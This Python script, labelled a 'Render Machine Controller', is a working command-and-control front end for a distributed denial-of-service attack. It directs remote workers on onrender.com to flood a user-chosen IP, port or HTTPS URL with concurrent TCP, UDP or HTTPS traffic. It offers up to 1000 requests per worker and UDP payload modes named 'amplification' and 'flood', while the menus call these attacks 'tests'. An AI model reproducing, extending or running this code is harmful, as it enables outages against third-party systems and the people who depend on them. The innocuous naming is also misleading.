#!/usr/bin/env python3
"""
Render Machine Controller
-------------------------
Direct control of render workers via their URLs.

Configuration:
  Edit the WORKERS list below with your render machine URLs.

No server needed - controller directly sends commands to workers.
"""
import json
import os
import sys
import time
from http.client import HTTPConnection, HTTPSConnection
from urllib.parse import urlparse
from datetime import datetime
from typing import Dict, List, Optional

# ============================================================================
# CONFIGURATION - Edit your render machine URLs here
# ============================================================================
WORKERS = [
    {"name": "Render-1", "url": "https://onezv.onrender.com"},
    {"name": "Render-2", "url": "https://onezv-1.onrender.com"},
    {"name": "Render-3", "url": "https://onezv-2.onrender.com"},
]
# ============================================================================

class RenderController:
    def __init__(self):
        self.workers = WORKERS
        self.selected_workers: List[int] = []
        self.requests_per_worker = 100
        self.udp_payload_size = 1024
        self.udp_payload_type = "random"
        self.udp_packet_count = 1
        self.worker_stats = {}
    
    def api_call(self, worker: dict, method: str, path: str, body: Optional[dict] = None) -> dict:
        """Make HTTP request to worker via their URL"""
        parsed = urlparse(worker["url"])
        use_https = parsed.scheme == "https"
        host = parsed.netloc
        
        if use_https:
            conn = HTTPSConnection(host, timeout=10)
        else:
            conn = HTTPConnection(host, timeout=10)
        
        try:
            headers = {}
            
            if body is not None:
                payload = json.dumps(body).encode("utf-8")
                headers["Content-Type"] = "application/json"
                headers["Content-Length"] = str(len(payload))
            else:
                payload = None
            
            conn.request(method, path, payload, headers)
            response = conn.getresponse()
            
            if response.status >= 400:
                error_data = response.read().decode("utf-8")
                raise RuntimeError(f"HTTP {response.status}: {error_data}")
            
            return json.loads(response.read().decode("utf-8"))
        finally:
            conn.close()
    
    def clear_screen(self):
        """Clear terminal screen"""
        os.system('cls' if os.name == 'nt' else 'clear')
    
    def print_header(self):
        """Print application header"""
        online_count = sum(1 for w in self.worker_stats.values() if w.get("online", False))
        total_count = len(self.workers)
        
        print("\n" + "=" * 70)
        print("             RENDER MACHINE CONTROLLER")
        print("=" * 70)
        print(f"  Machines: {online_count}/{total_count} online")
        print(f"  Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        print("=" * 70)
    
    def print_separator(self):
        """Print section separator"""
        print("-" * 70)
    
    def check_workers(self):
        """Check health status of all workers"""
        print("[*] Checking worker status...")
        self.worker_stats = {}
        
        for idx, worker in enumerate(self.workers):
            try:
                data = self.api_call(worker, "GET", "/health")
                self.worker_stats[idx] = {
                    "online": True,
                    "name": data.get("name", worker.get("name", "Unknown")),
                    "concurrency": data.get("concurrency", 0),
                    "stats": data.get("stats", {})
                }
            except Exception as exc:
                self.worker_stats[idx] = {
                    "online": False,
                    "error": str(exc)
                }
    
    def list_workers(self, show_header: bool = True):
        """List all configured workers"""
        if show_header:
            self.clear_screen()
            self.print_header()
            print("\n[WORKER STATUS]\n")
        
        self.check_workers()
        
        if not self.workers:
            print("  [!] No workers configured")
            print("  [*] Edit WORKERS list at the top of render_controller.py")
            return []
        
        print(f"  {'#':<3} {'NAME':<20} {'URL':<35} {'STATUS':<10} {'ACTIVE'}")
        self.print_separator()
        
        for idx, worker in enumerate(self.workers):
            selected = "[x]" if idx in self.selected_workers else "[ ]"
            name = worker.get("name", "Unknown")
            url = worker.get("url", "")[:33]
            
            stat = self.worker_stats.get(idx, {})
            if stat.get("online"):
                status = "[+] ONLINE"
                stats_data = stat.get("stats", {})
                active = stats_data.get("active", 0)
                concurrency = stat.get("concurrency", 0)
                active_str = f"{active}/{concurrency}" if concurrency else "N/A"
            else:
                status = "[-] OFFLINE"
                active_str = "N/A"
            
            print(f"  {selected} {idx+1:>2}. {name:<20} {url:<35} {status:<10} {active_str}")
        
        return self.workers
    
    def select_workers(self):
        """Interactive worker selection"""
        worker_list = self.list_workers()
        if not worker_list:
            input("\nPress Enter to continue...")
            return
        
        print(f"\n  Currently selected: {len(self.selected_workers)} worker(s)")
        self.print_separator()
        print("\n  Options:")
        print("    all       - Select all workers")
        print("    online    - Select only online workers")
        print("    none      - Clear selection")
        print("    1,2,3     - Select specific workers by number")
        print("    1-5       - Select range of workers")
        print("    cancel    - Return to main menu")
        
        choice = input("\n  Select workers > ").strip().lower()
        
        if choice == "cancel":
            return
        elif choice == "all":
            self.selected_workers = list(range(len(worker_list)))
            print(f"  [+] Selected all {len(self.selected_workers)} workers")
        elif choice == "online":
            self.selected_workers = [i for i, s in self.worker_stats.items() if s.get("online")]
            print(f"  [+] Selected {len(self.selected_workers)} online workers")
        elif choice == "none":
            self.selected_workers = []
            print("  [+] Selection cleared")
        else:
            try:
                indices = []
                for part in choice.split(","):
                    if "-" in part:
                        start, end = map(int, part.split("-"))
                        indices.extend(range(start, end + 1))
                    else:
                        indices.append(int(part))
                
                self.selected_workers = []
                for idx in indices:
                    if 1 <= idx <= len(worker_list):
                        self.selected_workers.append(idx - 1)
                
                print(f"  [+] Selected {len(self.selected_workers)} worker(s)")
            except Exception as exc:
                print(f"  [ERROR] Invalid selection: {exc}")
        
        input("\nPress Enter to continue...")
    
    def configure_request_rate(self):
        """Configure number of concurrent requests per worker"""
        self.clear_screen()
        self.print_header()
        print("\n[CONCURRENCY CONFIGURATION]\n")
        self.print_separator()
        print(f"\n  Current: {self.requests_per_worker} concurrent requests per worker")
        print(f"  Selected workers: {len(self.selected_workers)}")
        print(f"  Total concurrent: {self.requests_per_worker * len(self.selected_workers)}")
        self.print_separator()
        
        try:
            rate = input("\n  Enter concurrent requests per worker (1-1000): ").strip()
            if not rate:
                return
            
            rate = int(rate)
            if 1 <= rate <= 1000:
                self.requests_per_worker = rate
                print(f"  [+] Concurrency set to {rate} per worker")
            else:
                print("  [ERROR] Must be between 1 and 1000")
        except ValueError:
            print("  [ERROR] Invalid number")
        except KeyboardInterrupt:
            pass
        
        input("\nPress Enter to continue...")
    
    def configure_udp_payload(self):
        """Configure UDP payload settings"""
        self.clear_screen()
        self.print_header()
        print("\n[UDP PAYLOAD CONFIGURATION]\n")
        self.print_separator()
        print(f"\n  Current Settings:")
        print(f"    Payload Size: {self.udp_payload_size} bytes (max: 65507)")
        print(f"    Payload Type: {self.udp_payload_type}")
        print(f"    Packets per Request: {self.udp_packet_count}")
        
        print(f"\n  Available Payload Types:")
        print(f"    random         - Standard random bytes")
        print(f"    pattern        - Repeating ASCII pattern")
        print(f"    amplification  - Structured with headers")
        print(f"    flood          - High-entropy random data")
        
        self.print_separator()
        
        try:
            print("\n  [Enter to keep current value]")
            
            size = input(f"  Payload size (1-65507) [{self.udp_payload_size}]: ").strip()
            if size:
                size = int(size)
                if 1 <= size <= 65507:
                    self.udp_payload_size = size
                else:
                    print("  [ERROR] Size must be 1-65507")
            
            ptype = input(f"  Payload type (random/pattern/amplification/flood) [{self.udp_payload_type}]: ").strip().lower()
            if ptype and ptype in ["random", "pattern", "amplification", "flood"]:
                self.udp_payload_type = ptype
            elif ptype:
                print("  [ERROR] Invalid payload type")
            
            packets = input(f"  Packets per request (1-1000) [{self.udp_packet_count}]: ").strip()
            if packets:
                packets = int(packets)
                if 1 <= packets <= 1000:
                    self.udp_packet_count = packets
                else:
                    print("  [ERROR] Packets must be 1-1000")
            
            print(f"\n  [+] UDP configuration updated")
        except ValueError:
            print("  [ERROR] Invalid input")
        except KeyboardInterrupt:
            pass
        
        input("\nPress Enter to continue...")
    
    def send_requests(self, kind: str, target: str, port: Optional[int] = None):
        """Send requests to selected workers"""
        if not self.selected_workers:
            print("  [!] No workers selected!")
            return
        
        task = {"kind": kind, "target": target, "count": self.requests_per_worker}
        if port is not None:
            task["port"] = port
        
        # Add UDP-specific parameters
        if kind == "udp":
            task["size"] = self.udp_payload_size
            task["payload_type"] = self.udp_payload_type
            task["packet_count"] = self.udp_packet_count
        
        print(f"\n  [*] Sending {self.requests_per_worker} concurrent requests to each worker...\n")
        
        total_sent = 0
        failed = 0
        
        for idx in self.selected_workers:
            worker = self.workers[idx]
            try:
                result = self.api_call(worker, "POST", "/task", task)
                queued = result.get("queued", 0)
                total_sent += queued
                print(f"    [+] {worker.get('name', 'Unknown')}: Queued {queued} requests")
            except Exception as exc:
                failed += 1
                print(f"    [-] {worker.get('name', 'Unknown')}: Failed - {exc}")
        
        print(f"\n  [*] Total queued: {total_sent} requests")
        if failed > 0:
            print(f"  [!] Failed workers: {failed}")
    
    def send_tcp_test(self):
        """Send TCP connection test"""
        self.clear_screen()
        self.print_header()
        print("\n[TCP CONNECTION TEST]\n")
        self.print_separator()
        
        if not self.selected_workers:
            print("  [!] No workers selected! Select workers first.")
            input("\nPress Enter to continue...")
            return
        
        try:
            target = input("  Target IP/hostname: ").strip()
            if not target:
                return
            
            port = int(input("  Target port: ").strip())
            if not 1 <= port <= 65535:
                print("  [ERROR] Port must be 1-65535")
                input("\nPress Enter to continue...")
                return
            
            print(f"\n  Target: {target}:{port}")
            print(f"  Workers: {len(self.selected_workers)}")
            print(f"  Concurrent per worker: {self.requests_per_worker}")
            print(f"  Total concurrent: {self.requests_per_worker * len(self.selected_workers)}")
            
            confirm = input("\n  Send requests? [y/N]: ").strip().lower()
            if confirm != "y":
                return
            
            self.send_requests("tcp", target, port)
        except ValueError:
            print("  [ERROR] Invalid port number")
        except KeyboardInterrupt:
            print("\n  [!] Cancelled")
        
        input("\nPress Enter to continue...")
    
    def send_udp_test(self):
        """Send UDP test with advanced payload"""
        self.clear_screen()
        self.print_header()
        print("\n[UDP TEST]\n")
        self.print_separator()
        
        if not self.selected_workers:
            print("  [!] No workers selected! Select workers first.")
            input("\nPress Enter to continue...")
            return
        
        try:
            target = input("  Target IP/hostname: ").strip()
            if not target:
                return
            
            port = int(input("  Target port: ").strip())
            if not 1 <= port <= 65535:
                print("  [ERROR] Port must be 1-65535")
                input("\nPress Enter to continue...")
                return
            
            print(f"\n  Target: {target}:{port}")
            print(f"  Workers: {len(self.selected_workers)}")
            print(f"  Concurrent per worker: {self.requests_per_worker}")
            print(f"  Payload: {self.udp_payload_size} bytes ({self.udp_payload_type})")
            print(f"  Packets per request: {self.udp_packet_count}")
            print(f"  Total concurrent: {self.requests_per_worker * len(self.selected_workers)}")
            print(f"  Total packets: {self.requests_per_worker * len(self.selected_workers) * self.udp_packet_count}")
            
            confirm = input("\n  Send requests? [y/N]: ").strip().lower()
            if confirm != "y":
                return
            
            self.send_requests("udp", target, port)
        except ValueError:
            print("  [ERROR] Invalid port number")
        except KeyboardInterrupt:
            print("\n  [!] Cancelled")
        
        input("\nPress Enter to continue...")
    
    def send_udp_echo_test(self):
        """Send UDP echo test"""
        self.clear_screen()
        self.print_header()
        print("\n[UDP ECHO TEST]\n")
        self.print_separator()
        
        if not self.selected_workers:
            print("  [!] No workers selected! Select workers first.")
            input("\nPress Enter to continue...")
            return
        
        try:
            target = input("  Target IP/hostname: ").strip()
            if not target:
                return
            
            port = int(input("  Target port: ").strip())
            if not 1 <= port <= 65535:
                print("  [ERROR] Port must be 1-65535")
                input("\nPress Enter to continue...")
                return
            
            print(f"\n  Target: {target}:{port}")
            print(f"  Workers: {len(self.selected_workers)}")
            print(f"  Concurrent per worker: {self.requests_per_worker}")
            print(f"  Total concurrent: {self.requests_per_worker * len(self.selected_workers)}")
            
            confirm = input("\n  Send requests? [y/N]: ").strip().lower()
            if confirm != "y":
                return
            
            self.send_requests("udp_echo", target, port)
        except ValueError:
            print("  [ERROR] Invalid port number")
        except KeyboardInterrupt:
            print("\n  [!] Cancelled")
        
        input("\nPress Enter to continue...")
    
    def send_https_test(self):
        """Send HTTPS GET test"""
        self.clear_screen()
        self.print_header()
        print("\n[HTTPS GET TEST]\n")
        self.print_separator()
        
        if not self.selected_workers:
            print("  [!] No workers selected! Select workers first.")
            input("\nPress Enter to continue...")
            return
        
        try:
            url = input("  HTTPS URL: ").strip()
            if not url.startswith("https://"):
                print("  [ERROR] URL must start with https://")
                input("\nPress Enter to continue...")
                return
            
            print(f"\n  Target: {url}")
            print(f"  Workers: {len(self.selected_workers)}")
            print(f"  Concurrent per worker: {self.requests_per_worker}")
            print(f"  Total concurrent: {self.requests_per_worker * len(self.selected_workers)}")
            
            confirm = input("\n  Send requests? [y/N]: ").strip().lower()
            if confirm != "y":
                return
            
            self.send_requests("https", url)
        except KeyboardInterrupt:
            print("\n  [!] Cancelled")
        
        input("\nPress Enter to continue...")
    
    def show_summary(self):
        """Show configuration summary"""
        self.clear_screen()
        self.print_header()
        print("\n[CONFIGURATION SUMMARY]\n")
        self.print_separator()
        
        self.check_workers()
        
        print(f"\n  Selected Workers: {len(self.selected_workers)}/{len(self.workers)}")
        for idx in self.selected_workers:
            worker = self.workers[idx]
            stat = self.worker_stats.get(idx, {})
            status = "[+]" if stat.get("online") else "[-]"
            name = worker.get("name", "Unknown")
            
            if stat.get("online"):
                stats_data = stat.get("stats", {})
                info = f"Active: {stats_data.get('active', 0)}, Total: {stats_data.get('total_requests', 0)}, OK: {stats_data.get('successful', 0)}, Fail: {stats_data.get('failed', 0)}"
                print(f"    {status} {name} - {info}")
            else:
                print(f"    {status} {name} - OFFLINE")
        
        if not self.selected_workers:
            print("    (none)")
        
        print(f"\n  Concurrent per Worker: {self.requests_per_worker}")
        print(f"  Total Concurrent: {self.requests_per_worker * len(self.selected_workers)}")
        print(f"\n  UDP Settings:")
        print(f"    Payload: {self.udp_payload_size} bytes ({self.udp_payload_type})")
        print(f"    Packets: {self.udp_packet_count} per request")
        
        self.print_separator()
        input("\nPress Enter to continue...")
    
    def main_menu(self):
        """Display main menu and handle user input"""
        while True:
            self.clear_screen()
            self.print_header()
            
            print(f"\n  Selected: {len(self.selected_workers)} worker(s)")
            print(f"  Concurrency: {self.requests_per_worker} per worker")
            print(f"  UDP: {self.udp_payload_size}B {self.udp_payload_type}, {self.udp_packet_count} pkt/req")
            self.print_separator()
            
            print("\n  WORKER MANAGEMENT:")
            print("    1. List workers")
            print("    2. Select workers")
            print("    3. Configure concurrency")
            
            print("\n  ACTIONS:")
            print("    4. Send TCP connection test")
            print("    5. Send UDP test (advanced payload)")
            print("    6. Send UDP echo test")
            print("    7. Send HTTPS GET test")
            
            print("\n  CONFIGURATION:")
            print("    8. Configure UDP payload")
            print("    9. Show summary")
            
            print("\n  OTHER:")
            print("    0. Exit")
            
            self.print_separator()
            
            try:
                choice = input("\n  Select option > ").strip().lower()
                
                if choice == "0":
                    print("\n  [*] Goodbye!\n")
                    sys.exit(0)
                elif choice == "1":
                    self.list_workers()
                    input("\nPress Enter to continue...")
                elif choice == "2":
                    self.select_workers()
                elif choice == "3":
                    self.configure_request_rate()
                elif choice == "4":
                    self.send_tcp_test()
                elif choice == "5":
                    self.send_udp_test()
                elif choice == "6":
                    self.send_udp_echo_test()
                elif choice == "7":
                    self.send_https_test()
                elif choice == "8":
                    self.configure_udp_payload()
                elif choice == "9":
                    self.show_summary()
                else:
                    print("\n  [ERROR] Invalid option")
                    time.sleep(1)
            except KeyboardInterrupt:
                print("\n\n  [*] Goodbye!\n")
                sys.exit(0)
            except Exception as exc:
                print(f"\n  [ERROR] {exc}")
                input("\nPress Enter to continue...")


def main():
    """Entry point"""
    print("\n[*] Render Machine Controller")
    print("=" * 70)
    print(f"[*] Configured workers: {len(WORKERS)}")
    print("=" * 70)
    
    if not WORKERS:
        print("\n[ERROR] No workers configured!")
        print("Edit the WORKERS list at the top of render_controller.py")
        sys.exit(1)
    
    # Start UI
    controller = RenderController()
    controller.main_menu()


if __name__ == "__main__":
    main()
